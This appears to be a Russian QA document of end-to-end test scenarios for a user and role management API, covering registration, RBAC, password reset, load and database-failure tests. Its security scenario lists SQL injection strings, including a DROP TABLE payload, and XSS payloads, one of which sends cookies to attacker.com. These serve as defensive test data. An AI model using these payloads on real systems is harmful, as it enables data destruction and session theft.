# Тестовые сценарии (End-to-End)

## Введение

Данный документ описывает end-to-end тестовые сценарии, которые проверяют полные пользовательские flow и интеграцию между различными модулями системы.

---

## Сценарий 1: Полный жизненный цикл обычного пользователя

**ID**: E2E-SCENARIO-001  
**Приоритет**: P0 (Критический)  
**Длительность**: ~10 минут  
**Цель**: Проверить основной user journey от регистрации до удаления аккаунта

### Предусловия
- Приложение запущено
- База данных доступна
- Email для теста не используется: "newuser@example.com"

### Участники
- Новый пользователь (роль USER)

### Шаги выполнения

#### Шаг 1: Регистрация нового пользователя

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/register
Content-Type: application/json

{
  "name": "John Doe",
  "email": "newuser@example.com",
  "password": "Password123",
  "roleId": 2
}
```

**Проверки**:
- ✅ Status: 201 Created
- ✅ Response содержит user object (без password)
- ✅ Response содержит tokens (access, refresh)
- ✅ Сохранить accessToken для последующих запросов
- ✅ Сохранить userId для последующих запросов

**Переменные**:
- `USER_ID` = response.user.id
- `ACCESS_TOKEN` = response.tokens.access.token

---

#### Шаг 2: Логин с новыми credentials

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/login
Content-Type: application/json

{
  "email": "newuser@example.com",
  "password": "Password123"
}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Получены новые токены
- ✅ User data совпадает с зарегистрированным
- ✅ Обновить ACCESS_TOKEN

---

#### Шаг 3: Получение своих данных

**Запрос**:
```bash
GET http://localhost:3000/v1/users/{{USER_ID}}
Authorization: Bearer {{ACCESS_TOKEN}}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ User data корректна
- ✅ name: "John Doe"
- ✅ email: "newuser@example.com"
- ✅ role_id: 2
- ✅ password отсутствует в response

---

#### Шаг 4: Попытка доступа к чужим данным

**Запрос**:
```bash
GET http://localhost:3000/v1/users/1
Authorization: Bearer {{ACCESS_TOKEN}}
```

**Проверки**:
- ✅ Status: 403 Forbidden
- ✅ Доступ запрещен (не свой userId)
- ✅ Authorization работает корректно

---

#### Шаг 5: Попытка получить список всех пользователей

**Запрос**:
```bash
GET http://localhost:3000/v1/users
Authorization: Bearer {{ACCESS_TOKEN}}
```

**Проверки**:
- ✅ Status: 403 Forbidden
- ✅ USER не может получить список всех пользователей

---

#### Шаг 6: Обновление своего профиля

**Запрос**:
```bash
PATCH http://localhost:3000/v1/users/{{USER_ID}}
Authorization: Bearer {{ACCESS_TOKEN}}
Content-Type: application/json

{
  "name": "John Doe Updated",
  "email": "newuser_updated@example.com"
}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ name обновлен на "John Doe Updated"
- ✅ email обновлен на "newuser_updated@example.com"
- ✅ modified_date_time обновлен

---

#### Шаг 7: Проверка обновления

**Запрос**:
```bash
GET http://localhost:3000/v1/users/{{USER_ID}}
Authorization: Bearer {{ACCESS_TOKEN}}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Новые данные отображаются
- ✅ name: "John Doe Updated"
- ✅ email: "newuser_updated@example.com"

---

#### Шаг 8: Попытка удалить свой аккаунт

**Запрос**:
```bash
DELETE http://localhost:3000/v1/users/{{USER_ID}}
Authorization: Bearer {{ACCESS_TOKEN}}
```

**Проверки**:
- ✅ Status: 403 Forbidden (USER не может удалять, только ADMIN)
- ✅ Аккаунт НЕ удален

---

#### Шаг 9: Логин с обновленным email

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/login
Content-Type: application/json

{
  "email": "newuser_updated@example.com",
  "password": "Password123"
}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Логин со старым email больше не работает
- ✅ Логин с новым email работает

### Ожидаемый результат сценария
✅ Все шаги выполнены успешно  
✅ Authorization работает корректно  
✅ USER имеет доступ только к своим данным  
✅ Обновление профиля работает  

**Статус**: _[Pass/Fail/Blocked]_  
**Время выполнения**: _[XX минут]_  
**Примечания**: _[Комментарии]_

---

## Сценарий 2: Admin workflow - управление пользователями и ролями

**ID**: E2E-SCENARIO-002  
**Приоритет**: P0 (Критический)  
**Длительность**: ~15 минут  
**Цель**: Проверить административные функции управления системой

### Предусловия
- Существует ADMIN пользователь
- Credentials: admin@test.com / Admin123

### Участники
- Администратор (роль ADMIN)

### Шаги выполнения

#### Шаг 1: Логин как администратор

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/login
Content-Type: application/json

{
  "email": "admin@test.com",
  "password": "Admin123"
}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Сохранить ADMIN_ACCESS_TOKEN

**Переменные**:
- `ADMIN_TOKEN` = response.tokens.access.token

---

#### Шаг 2: Создание новой роли

**Запрос**:
```bash
POST http://localhost:3000/v1/roles
Authorization: Bearer {{ADMIN_TOKEN}}
Content-Type: application/json

{
  "name": "Editor",
  "description": "Can edit content but not delete"
}
```

**Проверки**:
- ✅ Status: 201 Created
- ✅ Role создана с id
- ✅ Сохранить ROLE_ID

**Переменные**:
- `NEW_ROLE_ID` = response.role.id

---

#### Шаг 3: Получение списка всех ролей

**Запрос**:
```bash
GET http://localhost:3000/v1/roles
Authorization: Bearer {{ADMIN_TOKEN}}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Массив содержит минимум 3 роли (admin, user, editor)
- ✅ Новая роль "Editor" присутствует в списке

---

#### Шаг 4: Создание пользователя с новой ролью

**Запрос**:
```bash
POST http://localhost:3000/v1/users
Authorization: Bearer {{ADMIN_TOKEN}}
Content-Type: application/json

{
  "name": "Editor User",
  "email": "editor@example.com",
  "password": "Editor123",
  "roleId": {{NEW_ROLE_ID}}
}
```

**Проверки**:
- ✅ Status: 201 Created
- ✅ User создан с role_id = NEW_ROLE_ID
- ✅ Сохранить EDITOR_USER_ID

**Переменные**:
- `EDITOR_USER_ID` = response.user.id

---

#### Шаг 5: Получение списка всех пользователей с пагинацией

**Запрос 1**:
```bash
GET http://localhost:3000/v1/users?page=1&limit=5
Authorization: Bearer {{ADMIN_TOKEN}}
```

**Запрос 2**:
```bash
GET http://localhost:3000/v1/users?page=2&limit=5
Authorization: Bearer {{ADMIN_TOKEN}}
```

**Проверки**:
- ✅ Обе страницы: Status 200
- ✅ Страница 1: максимум 5 пользователей
- ✅ Страница 2: следующие пользователи (без дублей)
- ✅ Pagination метаданные корректны

---

#### Шаг 6: Фильтрация пользователей по роли

**Запрос**:
```bash
GET http://localhost:3000/v1/users?roleId={{NEW_ROLE_ID}}
Authorization: Bearer {{ADMIN_TOKEN}}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Возвращен только "Editor User"
- ✅ Фильтрация работает

---

#### Шаг 7: Поиск пользователя по email

**Запрос**:
```bash
GET http://localhost:3000/v1/users?email=editor@example.com
Authorization: Bearer {{ADMIN_TOKEN}}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Возвращен только один пользователь
- ✅ Email совпадает с искомым

---

#### Шаг 8: Обновление чужого пользователя (ADMIN право)

**Запрос**:
```bash
PATCH http://localhost:3000/v1/users/{{EDITOR_USER_ID}}
Authorization: Bearer {{ADMIN_TOKEN}}
Content-Type: application/json

{
  "name": "Editor User Modified by Admin"
}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ ADMIN может обновлять других пользователей
- ✅ name обновлен
- ✅ Проверить через GET, что изменения применены

---

#### Шаг 9: Получение информации о конкретном пользователе

**Запрос**:
```bash
GET http://localhost:3000/v1/users/{{EDITOR_USER_ID}}
Authorization: Bearer {{ADMIN_TOKEN}}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ name: "Editor User Modified by Admin"
- ✅ Все данные актуальны

---

#### Шаг 10: Удаление пользователя

**Запрос**:
```bash
DELETE http://localhost:3000/v1/users/{{EDITOR_USER_ID}}
Authorization: Bearer {{ADMIN_TOKEN}}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ success: true

---

#### Шаг 11: Проверка удаления

**Запрос**:
```bash
GET http://localhost:3000/v1/users/{{EDITOR_USER_ID}}
Authorization: Bearer {{ADMIN_TOKEN}}
```

**Проверки**:
- ✅ Status: 404 Not Found
- ✅ Пользователь действительно удален

---

#### Шаг 12: Обновление роли

**Запрос**:
```bash
PATCH http://localhost:3000/v1/roles/{{NEW_ROLE_ID}}
Authorization: Bearer {{ADMIN_TOKEN}}
Content-Type: application/json

{
  "description": "Updated description for Editor role"
}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Description обновлен

---

#### Шаг 13: Удаление роли

**Запрос**:
```bash
DELETE http://localhost:3000/v1/roles/{{NEW_ROLE_ID}}
Authorization: Bearer {{ADMIN_TOKEN}}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Роль удалена
- ✅ Проверить CASCADE behavior (если были пользователи)

### Ожидаемый результат сценария
✅ ADMIN имеет полный контроль над системой  
✅ Все CRUD операции для Users и Roles работают  
✅ Пагинация и фильтрация работают корректно  

**Статус**: _[Pass/Fail/Blocked]_  
**Время выполнения**: _[XX минут]_

---

## Сценарий 3: Восстановление забытого пароля

**ID**: E2E-SCENARIO-003  
**Приоритет**: P1 (Высокий)  
**Длительность**: ~15 минут  
**Цель**: Проверить полный flow восстановления пароля

### Предусловия
- Пользователь зарегистрирован: forgotpass@example.com / OldPassword123
- SMTP сервер настроен и доступен
- Доступ к email inbox (или SMTP mock)

### Участники
- Зарегистрированный пользователь, забывший пароль

### Шаги выполнения

#### Шаг 1: Попытка логина с неправильным паролем

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/login
Content-Type: application/json

{
  "email": "forgotpass@example.com",
  "password": "WrongPassword123"
}
```

**Проверки**:
- ✅ Status: 401 Unauthorized
- ✅ Сообщение: "Invalid email or password"
- ✅ Пользователь не может войти

---

#### Шаг 2: Запрос восстановления пароля

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/forgot-password
Content-Type: application/json

{
  "email": "forgotpass@example.com"
}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Response: { success: true }
- ✅ Email отправлен на forgotpass@example.com

---

#### Шаг 3: Получение reset token из email

**Действия**:
1. Проверить inbox для forgotpass@example.com
2. Найти email с темой "Reset Password" или аналогичной
3. Извлечь reset token из ссылки

**Проверки**:
- ✅ Email получен в течение 1 минуты
- ✅ Email содержит reset link с token
- ✅ Link формата: `/v1/auth/reset-password?token=XXX`

**Переменные**:
- `RESET_TOKEN` = извлеченный токен

---

#### Шаг 4: Попытка сброса пароля со старым паролем (проверка, что reset required)

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/login
Content-Type: application/json

{
  "email": "forgotpass@example.com",
  "password": "OldPassword123"
}
```

**Проверки**:
- ✅ Status: 200 OK (старый пароль еще работает до сброса)

---

#### Шаг 5: Сброс пароля с валидным токеном

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/reset-password?token={{RESET_TOKEN}}
Content-Type: application/json

{
  "password": "NewPassword456"
}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Response: { success: true }

---

#### Шаг 6: Попытка логина со старым паролем

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/login
Content-Type: application/json

{
  "email": "forgotpass@example.com",
  "password": "OldPassword123"
}
```

**Проверки**:
- ✅ Status: 401 Unauthorized
- ✅ Старый пароль больше не работает

---

#### Шаг 7: Логин с новым паролем

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/login
Content-Type: application/json

{
  "email": "forgotpass@example.com",
  "password": "NewPassword456"
}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Новый пароль работает
- ✅ Токены получены
- ✅ Пользователь успешно вошел

---

#### Шаг 8: Попытка повторно использовать reset token

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/reset-password?token={{RESET_TOKEN}}
Content-Type: application/json

{
  "password": "AnotherPassword789"
}
```

**Проверки**:
- ✅ Status: 401 Unauthorized (токен уже использован)
- ✅ Пароль НЕ изменен на "AnotherPassword789"
- ✅ One-time use token работает корректно

---

#### Шаг 9: Проверка, что текущий пароль остался "NewPassword456"

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/login
Content-Type: application/json

{
  "email": "forgotpass@example.com",
  "password": "NewPassword456"
}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Пароль не был изменен повторным использованием токена

### Ожидаемый результат сценария
✅ Forgot password flow работает полностью  
✅ Email отправляется корректно  
✅ Reset token одноразовый  
✅ Старый пароль становится недействительным  

**Статус**: _[Pass/Fail/Blocked]_  
**Время выполнения**: _[XX минут]_

---

## Сценарий 4: Security Stress Test - попытки взлома

**ID**: E2E-SCENARIO-004  
**Приоритет**: P0 (Критический)  
**Длительность**: ~30 минут  
**Цель**: Проверить устойчивость системы к различным видам атак

### Предусловия
- Приложение запущено в production mode
- Существует тестовый USER аккаунт

### Атаки для тестирования

#### Атака 1: Brute Force Login

**Шаги**:
1. Отправить 100 неудачных попыток логина
2. Использовать разные пароли каждый раз
3. Email один и тот же

**Проверки**:
- ✅ После 20 попыток: Status 429 (Rate Limited)
- ✅ Rate limiting работает
- ✅ После 15 минут можно снова попробовать

---

#### Атака 2: SQL Injection - различные vectors

**Тест-данные**:
```sql
' OR '1'='1
' OR '1'='1' --
' OR '1'='1' /*
admin'--
' UNION SELECT NULL, NULL, NULL--
'; DROP TABLE user; --
' AND 1=CONVERT(int, (SELECT @@version))--
```

**Шаги**:
1. Для каждого payload отправить на различные endpoints:
   - Login (email поле)
   - Register (email, name поля)
   - Get users filter (name, email параметры)

**Проверки**:
- ✅ Все попытки заблокированы
- ✅ Status: 400 или 401
- ✅ БД не скомпрометирована
- ✅ Таблицы не удалены
- ✅ Данные не извлечены

---

#### Атака 3: XSS Injection - различные vectors

**Тест-данные**:
```html
<script>alert('xss')</script>
<img src=x onerror=alert('xss')>
<svg onload=alert('xss')>
<iframe src="javascript:alert('xss')">
<body onload=alert('xss')>
javascript:alert('xss')
<script>document.location='http://attacker.com?cookie='+document.cookie</script>
```

**Шаги**:
1. Для каждого payload:
   - Зарегистрировать пользователя с XSS в name
   - Создать роль с XSS в description
2. Получить данные обратно
3. Проверить Swagger UI

**Проверки**:
- ✅ Скрипты санитизированы
- ✅ Не выполняются при отображении
- ✅ Сохранены как plain text (escaped)

---

#### Атака 4: JWT Token Manipulation

**Тест-данные**:
1. Валидный USER token, но payload изменен (roleId: 1)
2. Expired token
3. Token с неверной signature
4. Token без signature части

**Шаги**:
1. Для каждого невалидного токена:
2. Попытаться получить доступ к ADMIN endpoint

**Проверки**:
- ✅ Все попытки отклонены
- ✅ Status: 401 Unauthorized
- ✅ Signature verification работает
- ✅ Expiration проверяется

---

#### Атака 5: Authorization Bypass - Elevation of Privilege

**Сценарии**:
1. USER пытается удалить другого пользователя
2. USER пытается создать роль
3. USER пытается получить список всех пользователей
4. USER пытается обновить свой roleId на 1 (ADMIN)

**Проверки**:
- ✅ Все попытки заблокированы
- ✅ Status: 403 Forbidden
- ✅ RBAC работает корректно
- ✅ Изменить свою роль невозможно

---

#### Атака 6: IDOR (Insecure Direct Object Reference)

**Шаги**:
1. USER с userId=5 залогинен
2. Попытаться получить GET `/v1/users/1`
3. Попытаться UPDATE `/v1/users/10`
4. Попытаться DELETE `/v1/users/20`

**Проверки**:
- ✅ Все попытки заблокированы
- ✅ Status: 403 Forbidden
- ✅ Доступ только к своим ресурсам

### Ожидаемый результат сценария
✅ Система устойчива ко всем протестированным атакам  
✅ Валидация и санитизация работают  
✅ Authorization нельзя обойти  
✅ Rate limiting защищает от brute force  

**Статус**: _[Pass/Fail/Blocked]_  
**Время выполнения**: _[XX минут]_

---

## Сценарий 5: Concurrent Operations - тестирование race conditions

**ID**: E2E-SCENARIO-005  
**Приоритет**: P1 (Высокий)  
**Длительность**: ~10 минут  
**Цель**: Проверить поведение при конкурентных операциях

### Предусловия
- Пользователь с userId=100 существует
- Данные: name="Original Name", email="concurrent@example.com"

### Инструменты
- Apache JMeter / k6 / или custom script для concurrent requests

### Тест 1: Concurrent Updates одного ресурса

**Шаги**:
1. Одновременно отправить 10 PATCH запросов на `/v1/users/100`
2. Каждый запрос обновляет name на разные значения:
   - "Name Update 1"
   - "Name Update 2"
   - ...
   - "Name Update 10"

**Проверки**:
- ✅ Все 10 запросов получили response (200 или ошибка)
- ✅ Нет database deadlocks
- ✅ Финальное состояние: один из "Name Update X" (последний applied)
- ✅ Data integrity сохранена (нет corrupted data)
- ✅ modified_date_time логичный

**Ожидаемый результат**:
- Последний запрос "wins"
- Или первый запрос "wins" (зависит от DB locking)
- Данные консистентны

---

### Тест 2: Concurrent DELETE и GET

**Шаги**:
1. Одновременно отправить:
   - DELETE `/v1/users/100` (5 запросов)
   - GET `/v1/users/100` (5 запросов)
2. Timing должен быть максимально одновременным

**Проверки**:
- ✅ DELETE: либо все 200, либо только первый 200, остальные 404
- ✅ GET: либо 200 (до удаления), либо 404 (после удаления)
- ✅ Нет partial deletes
- ✅ Нет database inconsistencies

---

### Тест 3: Concurrent Registration с одним email

**Шаги**:
1. Одновременно отправить 5 POST запросов на `/v1/auth/register`
2. Все с одинаковым email: "race@example.com"

**Проверки**:
- ✅ Только 1 запрос: Status 201
- ✅ Остальные 4: Status 400 (Email already taken)
- ✅ В БД создан только ОДИН пользователь
- ✅ Unique constraint работает
- ✅ Нет race condition

---

### Тест 4: Connection Pool под нагрузкой

**Шаги**:
1. Отправить 50 одновременных GET запросов на `/v1/users`
2. Connection pool: max=10

**Проверки**:
- ✅ Все запросы обработаны
- ✅ Connection pool управляет очередью
- ✅ Нет connection leaks
- ✅ Response time разумный (< 1s для каждого)

### Ожидаемый результат сценария
✅ Нет race conditions  
✅ Data integrity сохранена при concurrent operations  
✅ Database constraints работают  
✅ Connection pool справляется с нагрузкой  

**Статус**: _[Pass/Fail/Blocked]_  
**Время выполнения**: _[XX минут]_

---

## Сценарий 6: Production-Like Load Testing

**ID**: E2E-SCENARIO-006  
**Приоритет**: P1 (Высокий)  
**Длительность**: ~60 минут  
**Цель**: Проверить систему под реалистичной нагрузкой

### Параметры теста
- **Виртуальные пользователи**: 100
- **Ramp-up time**: 5 минут
- **Steady state duration**: 30 минут
- **Ramp-down time**: 5 минут

### Сценарий нагрузки (для каждого виртуального пользователя)

**Loop (повторять в течение теста)**:

1. **Регистрация** (10% пользователей)
   - POST `/v1/auth/register`
   - Think time: 1s

2. **Логин** (90% пользователей)
   - POST `/v1/auth/login`
   - Think time: 1s

3. **Получение своих данных** (50% после логина)
   - GET `/v1/users/{userId}`
   - Think time: 2s

4. **Обновление профиля** (20% после логина)
   - PATCH `/v1/users/{userId}`
   - Think time: 3s

5. **Получение списка пользователей** (если ADMIN) (5%)
   - GET `/v1/users`
   - Think time: 2s

6. **Think time между итерациями**: 5-10s (random)

### Метрики для сбора

**Response Time**:
- Average
- Median (50 percentile)
- 90 percentile
- 95 percentile
- 99 percentile
- Max

**Throughput**:
- Requests per second
- Successful requests per second

**Error Rate**:
- Total errors
- Error percentage
- Errors by status code (401, 403, 500, etc.)

**Resource Usage**:
- CPU utilization
- Memory usage
- Database connections active
- Database queries per second

### Success Criteria

**Must Have**:
- ✅ Error rate < 1%
- ✅ 95 percentile response time < 500ms
- ✅ Throughput > 100 req/s
- ✅ No memory leaks
- ✅ Database connections не исчерпываются

**Nice to Have**:
- ✅ 99 percentile response time < 1000ms
- ✅ Average response time < 200ms
- ✅ Error rate < 0.5%

### Ожидаемый результат сценария
✅ Система выдерживает 100+ concurrent users  
✅ Performance требования выполнены  
✅ Нет деградации производительности со временем  
✅ Нет memory leaks  

**Статус**: _[Pass/Fail/Blocked]_  
**Время выполнения**: _[XX минут]_

---

## Сценарий 7: Token Lifecycle Management

**ID**: E2E-SCENARIO-007  
**Приоритет**: P1 (Высокий)  
**Длительность**: ~35 минут  
**Цель**: Проверить полный жизненный цикл JWT токенов

### Предусловия
- Пользователь зарегистрирован

### Шаги выполнения

#### Шаг 1: Логин и получение токенов

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/login
```

**Проверки**:
- ✅ Access token expiration: +30 минут от текущего времени
- ✅ Refresh token expiration: +30 дней от текущего времени

**Переменные**:
- `ACCESS_TOKEN` = response.tokens.access.token
- `REFRESH_TOKEN` = response.tokens.refresh.token
- `ACCESS_EXPIRY` = response.tokens.access.expires
- `REFRESH_EXPIRY` = response.tokens.refresh.expires

---

#### Шаг 2: Использование access token сразу

**Запрос**:
```bash
GET http://localhost:3000/v1/users/{{USER_ID}}
Authorization: Bearer {{ACCESS_TOKEN}}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Токен работает сразу после выдачи

---

#### Шаг 3: Использование access token через 15 минут

**Шаги**:
1. Подождать 15 минут (половина времени жизни)
2. Отправить тот же GET запрос

**Проверки**:
- ✅ Status: 200 OK
- ✅ Токен все еще валиден

---

#### Шаг 4: Использование access token через 31 минуту (expired)

**Шаги**:
1. Подождать 31 минуту от выдачи токена
2. Отправить GET запрос

**Проверки**:
- ✅ Status: 401 Unauthorized
- ✅ Сообщение: "Token expired"
- ✅ Access token больше не валиден

---

#### Шаг 5: Использование refresh token для получения новых токенов

**Запрос**:
```bash
POST http://localhost:3000/v1/auth/refresh-tokens
Content-Type: application/json

{
  "refreshToken": "{{REFRESH_TOKEN}}"
}
```

**Проверки**:
- ✅ Status: 200 OK (если endpoint реализован)
- ✅ Получены новые access и refresh tokens
- ✅ Старый access token остается invalid
- ✅ Обновить ACCESS_TOKEN

**Примечание**: Проверить, реализован ли этот endpoint!

---

#### Шаг 6: Использование нового access token

**Запрос**:
```bash
GET http://localhost:3000/v1/users/{{USER_ID}}
Authorization: Bearer {{NEW_ACCESS_TOKEN}}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Новый токен работает

### Ожидаемый результат сценария
✅ Token lifecycle работает корректно  
✅ Access tokens истекают через 30 минут  
✅ Refresh tokens работают для получения новых токенов  
✅ Expired tokens отклоняются  

**Статус**: _[Pass/Fail/Blocked]_  
**Время выполнения**: _[~35 минут]_

---

## Сценарий 8: Data Integrity под нагрузкой

**ID**: E2E-SCENARIO-008  
**Приоритет**: P2 (Средний)  
**Длительность**: ~20 минут  
**Цель**: Проверить целостность данных при интенсивных операциях

### Предусловия
- База данных содержит 10 пользователей (userId: 1-10)
- ADMIN аккаунт для массовых операций

### Шаги выполнения

#### Фаза 1: Массовое создание пользователей

**Шаги**:
1. Создать 100 пользователей через POST `/v1/users`
2. Emails: user1@test.com, user2@test.com, ..., user100@test.com
3. Использовать параллельные запросы (10 одновременно)

**Проверки**:
- ✅ Все 100 пользователей созданы
- ✅ Нет дублей (unique email constraint)
- ✅ Все IDs уникальны
- ✅ created_date_time проставлен для всех

---

#### Фаза 2: Массовое чтение

**Шаги**:
1. GET `/v1/users` с разными параметрами пагинации
2. 50 одновременных запросов с page=1 до page=5

**Проверки**:
- ✅ Все запросы: Status 200
- ✅ Данные корректны
- ✅ Нет дублей в результатах
- ✅ Total count соответствует действительности

---

#### Фаза 3: Массовое обновление

**Шаги**:
1. Обновить всех созданных пользователей (name += " Updated")
2. 50 одновременных PATCH запросов

**Проверки**:
- ✅ Все обновления применены
- ✅ modified_date_time обновлен для всех
- ✅ Нет потерянных updates
- ✅ Нет corrupted data

---

#### Фаза 4: Массовое удаление

**Шаги**:
1. Удалить всех созданных тестовых пользователей
2. 50 одновременных DELETE запросов

**Проверки**:
- ✅ Все пользователи удалены
- ✅ GET запросы возвращают 404
- ✅ Database integrity сохранена
- ✅ Нет orphaned records

---

#### Фаза 5: Верификация финального состояния

**Шаги**:
1. GET `/v1/users` (получить всех)
2. Проверить, что остались только изначальные 10 пользователей

**Проверки**:
- ✅ Total count: 10
- ✅ Все тестовые пользователи удалены
- ✅ Изначальные пользователи не затронуты

### Ожидаемый результат сценария
✅ Data integrity под нагрузкой  
✅ Concurrent operations обрабатываются корректно  
✅ Нет race conditions  
✅ Database constraints работают  

**Статус**: _[Pass/Fail/Blocked]_  
**Время выполнения**: _[XX минут]_

---

## Сценарий 9: Negative Flow - все возможные ошибки

**ID**: E2E-SCENARIO-009  
**Приоритет**: P2 (Средний)  
**Длительность**: ~20 минут  
**Цель**: Проверить обработку всех видов ошибок

### Шаги выполнения

#### 1. Authentication Errors

```bash
# Логин без данных
POST /v1/auth/login
Body: {}
Expected: 400

# Логин без email
POST /v1/auth/login
Body: {"password": "Pass123"}
Expected: 400

# Логин без пароля
POST /v1/auth/login
Body: {"email": "test@test.com"}
Expected: 400

# Регистрация с коротким паролем
POST /v1/auth/register
Body: {"name": "Test", "email": "test@test.com", "password": "short", "roleId": 2}
Expected: 400

# Forgot password с несуществующим email
POST /v1/auth/forgot-password
Body: {"email": "notexist@example.com"}
Expected: 200 (не раскрывать, что email не существует)
```

#### 2. Authorization Errors

```bash
# Доступ без токена
GET /v1/users
Expected: 401

# Доступ с невалидным токеном
GET /v1/users
Authorization: Bearer invalid-token
Expected: 401

# USER пытается получить список всех
GET /v1/users
Authorization: Bearer {{USER_TOKEN}}
Expected: 403
```

#### 3. Validation Errors

```bash
# Email невалиден
POST /v1/auth/register
Body: {"email": "not-an-email", ...}
Expected: 400

# roleId не число
POST /v1/auth/register
Body: {"roleId": "string", ...}
Expected: 400

# Negative userId
GET /v1/users/-1
Expected: 404 или 400

# userId не число
GET /v1/users/abc
Expected: 400
```

#### 4. Not Found Errors

```bash
# Несуществующий user
GET /v1/users/99999
Expected: 404

# Несуществующая роль
GET /v1/roles/99999
Expected: 404

# Несуществующий endpoint
GET /v1/nonexistent
Expected: 404
```

#### 5. Duplicate Errors

```bash
# Дублирование email при регистрации
POST /v1/auth/register
Body: {"email": "existing@test.com", ...}
Expected: 400

# Обновление email на существующий
PATCH /v1/users/5
Body: {"email": "another_user@test.com"}
Expected: 400
```

### Проверки для всех ошибок
- ✅ Правильные status codes
- ✅ Понятные сообщения об ошибках
- ✅ JSON формат ответов
- ✅ Нет stack traces в production
- ✅ Ошибки залогированы

### Ожидаемый результат сценария
✅ Все типы ошибок обрабатываются корректно  
✅ Status codes соответствуют HTTP стандартам  
✅ Error messages информативны  

**Статус**: _[Pass/Fail/Blocked]_  
**Время выполнения**: _[XX минут]_

---

## Сценарий 10: Database Failure Recovery

**ID**: E2E-SCENARIO-010  
**Приоритет**: P1 (Высокий)  
**Длительность**: ~10 минут  
**Цель**: Проверить resilience при проблемах с БД

### Предусловия
- Приложение запущено и работает
- Есть доступ к PostgreSQL сервису

### Шаги выполнения

#### Шаг 1: Нормальная работа (baseline)

**Запрос**:
```bash
GET http://localhost:3000/v1/users
Authorization: Bearer {{ADMIN_TOKEN}}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Данные возвращаются

---

#### Шаг 2: Остановка PostgreSQL

**Команды**:
```bash
sudo systemctl stop postgresql
# или
docker stop postgres-container
```

**Проверки**:
- ✅ PostgreSQL остановлен

---

#### Шаг 3: Попытка запроса при отключенной БД

**Запрос**:
```bash
GET http://localhost:3000/v1/users
Authorization: Bearer {{ADMIN_TOKEN}}
```

**Проверки**:
- ✅ Status: 500 Internal Server Error
- ✅ Сообщение об ошибке (без технических деталей БД)
- ✅ Приложение не падает (process продолжает работать)
- ✅ Ошибка залогирована

---

#### Шаг 4: Несколько попыток

**Шаги**:
1. Отправить 5 запросов к разным endpoints
2. Все должны вернуть ошибки

**Проверки**:
- ✅ Все: Status 500
- ✅ Приложение стабильно (не падает)

---

#### Шаг 5: Восстановление PostgreSQL

**Команды**:
```bash
sudo systemctl start postgresql
# или
docker start postgres-container
```

**Проверки**:
- ✅ PostgreSQL запущен
- ✅ Подождать 5 секунд для reconnection

---

#### Шаг 6: Проверка восстановления работы

**Запрос**:
```bash
GET http://localhost:3000/v1/users
Authorization: Bearer {{ADMIN_TOKEN}}
```

**Проверки**:
- ✅ Status: 200 OK
- ✅ Данные возвращаются корректно
- ✅ Приложение автоматически reconnected
- ✅ Или требуется restart (задокументировать)

---

#### Шаг 7: Полная функциональность восстановлена

**Запросы**:
1. POST `/v1/auth/login` (новый логин)
2. PATCH `/v1/users/{userId}` (обновление)
3. GET `/v1/roles` (чтение ролей)

**Проверки**:
- ✅ Все операции работают
- ✅ Система полностью функциональна

### Ожидаемый результат сценария
✅ Система gracefully обрабатывает потерю БД  
✅ Приложение не падает  
✅ Автоматическое восстановление при reconnect  
✅ Понятные error messages для users  

**Статус**: _[Pass/Fail/Blocked]_  
**Время выполнения**: _[XX минут]_

---

## Сценарий 11: API Versioning и Backward Compatibility

**ID**: E2E-SCENARIO-011  
**Приоритет**: P3 (Низкий)  
**Длительность**: ~5 минут  
**Цель**: Проверить версионирование API

### Шаги выполнения

#### Тест 1: Endpoints с версией v1

**Запрос**:
```bash
GET http://localhost:3000/v1/users
```

**Проверки**:
- ✅ Работает корректно

---

#### Тест 2: Endpoints без версии

**Запрос**:
```bash
GET http://localhost:3000/users
```

**Проверки**:
- ✅ Status: 404 (версия обязательна)

---

#### Тест 3: Endpoints с несуществующей версией

**Запрос**:
```bash
GET http://localhost:3000/v2/users
```

**Проверки**:
- ✅ Status: 404

### Ожидаемый результат сценария
✅ API versioning работает  
✅ Только /v1/ endpoints доступны  

**Статус**: _[Pass/Fail/Blocked]_

---

## Матрица покрытия сценариями

| Функциональность | Сценарии | Покрытие |
|------------------|----------|----------|
| User Registration | 1, 4, 5, 6, 9 | 100% |
| User Login | 1, 3, 4, 6, 7, 9 | 100% |
| User CRUD | 1, 2, 5, 8 | 100% |
| Forgot Password | 3 | 100% |
| JWT Lifecycle | 7 | 100% |
| RBAC | 1, 2, 4 | 100% |
| Security | 4 | 100% |
| Performance | 6 | 100% |
| Database Resilience | 10 | 100% |
| Concurrent Operations | 5, 8 | 100% |

---

## Шаблон для новых сценариев

```markdown
## Сценарий X: Название сценария

**ID**: E2E-SCENARIO-00X  
**Приоритет**: P0/P1/P2/P3  
**Длительность**: ~XX минут  
**Цель**: Описание цели сценария

### Предусловия
